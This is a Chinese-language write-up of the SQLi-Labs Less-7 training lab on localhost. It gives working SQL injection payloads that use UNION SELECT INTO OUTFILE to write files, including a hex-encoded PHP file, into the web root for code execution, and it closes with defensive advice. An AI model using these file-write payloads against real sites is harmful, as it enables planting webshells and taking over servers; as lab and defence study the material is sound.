# SQLi-Labs Less-7 文件写入 通关笔记

> 前六关都在"读数据"，这一关换了个玩法：**往服务器上写文件。**
>
> 页面自己都提示了：`You are in.... Use outfile......`

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-7 (Dump into Outfile) |
| 地址 | `http://localhost/sqli-labs/Less-7/` |
| 参数 | `id`（GET） |
| 类型 | 字符型 + **双层括号** + 无回显位 |
| 目标 | 用 `into outfile` 把文件写到服务器上，再访问它 |

**这一关的终点不是"看到密码"，是"让服务器执行我的代码"。**

---

## 二、环境准备（这一步最容易卡住）

### 2.1 后台代码

```php
$sql="SELECT * FROM users WHERE id=(('$id')) LIMIT 0,1";
```

**双层括号 + 单引号 → 闭合是 `'))`**

### 2.2 MySQL 必须允许导出文件

**第一件要确认的事：`secure_file_priv`。**

```sql
show variables like 'secure_file_priv';
```

| 值 | 含义 |
| --- | --- |
| `NULL` | **禁止导出（默认）** |
| 空 `''` | 不限制目录 |
| 某个路径 | 只能导出到那个目录 |

**我的环境一开始是 `NULL`，写文件直接报：**

```
The MySQL server is running with the --secure-file-priv option
so it cannot execute this statement
```

**解决：改 `my.ini`**

```ini
[mysqld]
secure_file_priv=
```

**然后重启 MySQL。**

### 2.3 三个必要条件

| 条件 | 说明 |
| --- | --- |
| MySQL 用户有 `FILE` 权限 | `root` 默认有 |
| `secure_file_priv` 允许 | 上面那步 |
| 目标目录存在且可写 | 一般写网站目录下 |

**缺一个都写不进去。**

---

## 三、判断闭合

### 3.1 先正常查

```
http://localhost/sqli-labs/Less-7/?id=1
```

页面显示：

```
You are in.... Use outfile......
```

### 3.2 加单引号

```
?id=1'
```

页面显示：

```
You have an error in your SQL syntax
```

### 3.3 补两个括号

```
?id=1')) --+
```

页面恢复：

```
You are in.... Use outfile......
```

**判定：闭合符 = `'))`**

### 3.4 为什么是两个括号

```sql
SELECT * FROM users WHERE id=(('1')) LIMIT 0,1
                          ↑↑   ↑↑
                       外层括号 内层括号
```

**后台套了两层，所以闭合要写两个 `)`。**

---

## 四、确认没有回显位

```
?id=-1')) union select 1,2,3 --+
```

页面显示：

```
You are in.... Use outfile......
```

**注意：`1`、`2`、`3` 都没显示出来。**

**说明这一关没有回显位——union 能执行，但结果不打印。**

**所以这关不能靠"看数据"，要靠"写文件"。**

---

## 五、写文件（分两步）

### 5.1 第一步：写个 txt，确认能写

```
http://localhost/sqli-labs/Less-7/?id=-1')) union select 1,2,'L7_WRITE_OK' into outfile 'D:/phpstudy_pro/WWW/sqli-labs/u7test.txt' --+
```

**页面显示 `You are in....` = 写入成功。**

**去目录检查：**

```
D:\phpstudy_pro\WWW\sqli-labs\u7test.txt
```

**内容：**

```
1	2	L7_WRITE_OK
```

> 三列用 Tab 分隔，因为 `select 1,2,'L7_WRITE_OK'` 是三列。

### 5.2 第二步：写一个能执行的 PHP 文件

**payload 里直接写 `<?php ... ?>` 容易出问题（引号、尖括号），所以用十六进制。**

要写的内容：

```php
<?php echo 'L7_SHELL_OK'; ?>
```

转成十六进制：

```
0x3c3f706870206563686f20274c375f5348454c4c5f4f4b273b203f3e
```

完整 payload：

```
http://localhost/sqli-labs/Less-7/?id=-1')) union select 1,2,0x3c3f706870206563686f20274c375f5348454c4c5f4f4b273b203f3e into outfile 'D:/phpstudy_pro/WWW/sqli-labs/u7shell.php' --+
```

### 5.3 访问验证

```
http://localhost/sqli-labs/u7shell.php
```

页面显示：

```
1	2	L7_SHELL_OK
```

**`L7_SHELL_OK` 是我写的 PHP 代码执行后的输出。**

**说明：文件写进去了，而且 PHP 被解析执行了。**

---

## 六、原理分析

### 6.1 `into outfile` 是什么

```sql
SELECT ... INTO OUTFILE '文件路径'
```

**作用：把查询结果写进一个文件。**

**等于"借数据库的手，往服务器硬盘上写文件"。**

### 6.2 为什么这是最危险的一步

| 阶段 | 能力 |
| --- | --- |
| union 注入 | 读数据 |
| 报错注入 | 读数据 |
| 盲注 | 读数据（慢） |
| **into outfile** | **写文件 → 写 webshell → 控制服务器** |

**从"偷看"变成"住进去"。**

### 6.3 写出来的文件为什么能执行

| 条件 | 说明 |
| --- | --- |
| 后缀是 `.php` | Apache 交给 PHP 解析器 |
| 文件在网站目录下 | 能通过 URL 访问 |
| 内容有 `<?php ?>` | 会被当代码执行 |

**三个条件都满足 → 写进去就是后门。**

### 6.4 为什么用十六进制

```sql
-- 直接写字符串：引号、尖括号容易冲突
union select 1,2,'<?php echo "ok"; ?>'

-- 用十六进制：干净，没有特殊字符
union select 1,2,0x3c3f706870...
```

**MySQL 会把 `0x...` 当字符串处理。**

**怎么转十六进制：**

| 方法 | 命令 |
| --- | --- |
| MySQL | `select hex('你的字符串');` |
| Python | `'字符串'.encode().hex()` |
| 在线工具 | 搜"字符串转十六进制" |

---

## 七、踩坑记录（这一节最重要）

下面每一条都是我实际踩过的。

### 坑 1：服务停了，页面打不开

**现象：**

```
无法连接到远程服务器
```

**原因：** Apache 和 MySQL 都没在运行。

**排查：**

```powershell
Test-NetConnection -ComputerName 127.0.0.1 -Port 80 -InformationLevel Quiet
Test-NetConnection -ComputerName 127.0.0.1 -Port 3306 -InformationLevel Quiet
```

**两个都返回 `False` = 服务没起。**

**解决：** 去 phpStudy 面板点「启动」，或者用命令行拉起。

---

### 坑 2：`secure_file_priv` 默认禁止写文件

**现象：**

```
The MySQL server is running with the --secure-file-priv option
so it cannot execute this statement
```

**原因：** MySQL 5.7 的 `secure_file_priv` 默认是 `NULL`，等于禁止导出。

**解决：**

```ini
# D:\phpstudy_pro\Extensions\MySQL5.7.26\my.ini
[mysqld]
secure_file_priv=
```

**改完必须重启 MySQL。**

**验证：**

```sql
select ifnull(@@secure_file_priv, '(NULL)');
```

**返回空 = 不限制。**

---

### 坑 3：页面说"语法错误"，其实是成功了

**现象：**

第一次提交 `into outfile` 后，页面显示：

```
You have an error in your SQL syntax File '...' already exists
```

**看着像失败，其实文件已经写进去了。**

**原因：** L7 的源码把提示写死了：

```php
}else{
    echo 'You have an error in your SQL syntax';   // ← 固定字符串，不管什么错都输出
    print_r(mysqli_error($con1));                  // ← 真正的错误在这里
}
```

**所以要看后半句，不能只看前半句。**

| 后半句 | 真实含义 |
| --- | --- |
| `File '...' already exists` | 文件已存在（**上一次其实成功了**） |
| `secure-file-priv option` | 没开文件导出 |
| `Can't create/write to file` | 路径不可写 |
| `near '...'` | 才是真的语法错误 |

---

### 坑 4：`into outfile` 不能覆盖已存在的文件

**现象：**

```
File 'D:/.../u7test.txt' already exists
```

**原因：** MySQL 的 `into outfile` **不会覆盖**已有文件。

**解决：**

| 办法 | 操作 |
| --- | --- |
| 先删文件 | 手动删掉再跑 |
| 换文件名 | `u7test2.txt` |
| 用 `into dumpfile` | 同样不能覆盖 |

**这也是个安全特性——防止误删数据。**

---

### 坑 5：找错文件夹

**现象：** 写完文件，在 `Less-7` 目录里找不到。

**原因：** payload 里写的路径是 `sqli-labs/u7test.txt`，不是 `sqli-labs/Less-7/u7test.txt`。

**教训：** **payload 里写的是什么路径，就去哪找，别凭感觉。**

---

### 坑 6：union select 1,2,3 "没反应"

**现象：**

```
?id=-1')) union select 1,2,3 --+
```

页面只显示 `You are in....`，看不到 1、2、3。

**这不是失败，是"没有回显位"。**

**判断标准：**

| 页面 | 含义 |
| --- | --- |
| `You are in....` | ✅ 查询成功 |
| `You have an error...` + 真实错误 | ❌ 失败了 |

**看不到数据 ≠ 语句没执行。**

---

## 八、和前六关对比

### 8.1 一览表

| | L1 | L2 | L3 | L4 | L5 | L6 | **L7** |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 闭合 | `'` | 无 | `')` | `")` | `'` | `"` | **`'))`** |
| 回显位 | 有 | 有 | 有 | 有 | 无 | 无 | **无** |
| 方法 | union | union | union | union | 盲注 | 盲注 | **写文件** |
| 终点 | 读数据 | 读数据 | 读数据 | 读数据 | 读数据 | 读数据 | **RCE** |

### 8.2 两条线

```
闭合方式：
  '  →  无  →  ')  →  ")  →  '  →  "  →  '))

回显位：
  有  →  有  →  有  →  有  →  无  →  无  →  无

方法：
  union → union → union → union → 盲注 → 盲注 → 写文件
```

### 8.3 关键转折

**L1~L6 的终点都是"看到数据"。**

**L7 的终点是"在服务器上留下东西"。**

**这是质的差别：从"信息泄露"升级到"代码执行"。**

---

## 九、防御怎么写

### 9.1 数据库层（最直接）

```ini
# my.ini
secure_file_priv=/var/lib/mysql-files/
```

**限制 MySQL 只能往指定目录写文件，而且那个目录不在网站根下。**

**或者直接设为 `NULL`（禁止）。**

### 9.2 权限层

```sql
-- 不要给业务账号 FILE 权限
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app'@'localhost';
```

**没有 FILE 权限，`into outfile` 直接失败。**

### 9.3 代码层

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**预编译让输入永远是数据。**

### 9.4 Web 层

```nginx
# 网站目录禁止写权限
location ~ \.php$ {
    deny all;   # 上传目录不允许执行
}
```

**即使写进来了，也不能执行。**

### 9.5 三层一起上

| 层 | 手段 | 挡住什么 |
| --- | --- | --- |
| 代码 | 预编译 | 注入本身 |
| 数据库 | 禁 FILE + 限目录 | 写文件 |
| Web | 目录不可写/不可执行 | 执行 |

**任何一层单独都能救，但最好都做。**

---

## 十、总结

### 本关 payload

**判断闭合：**

```
?id=1')) --+
```

**写 txt：**

```
?id=-1')) union select 1,2,'L7_WRITE_OK' into outfile 'D:/phpstudy_pro/WWW/sqli-labs/u7test.txt' --+
```

**写 PHP（十六进制）：**

```
?id=-1')) union select 1,2,0x3c3f706870206563686f20274c375f5348454c4c5f4f4b273b203f3e into outfile 'D:/phpstudy_pro/WWW/sqli-labs/u7shell.php' --+
```

**访问：**

```
http://localhost/sqli-labs/u7shell.php
```

### 一句话

> **L7 的终点不是"看到数据"，是"在服务器上写下一个能执行的文件"。**
>
> **`into outfile` 就是那把"从数据库伸到文件系统"的手。**

### 三个必须记住的坑

| 坑 | 记住什么 |
| --- | --- |
| `secure_file_priv` | 默认禁止写文件，要改 my.ini |
| 页面报错文案 | L7 的 "You have an error" 是写死的，要看后半句 |
| 文件已存在 | `into outfile` 不覆盖，要么删要么换名 |

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MySQL: SELECT ... INTO OUTFILE](https://dev.mysql.com/doc/refman/8.0/en/select-into.html)
- [MySQL: secure_file_priv](https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html#sysvar_secure_file_priv)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
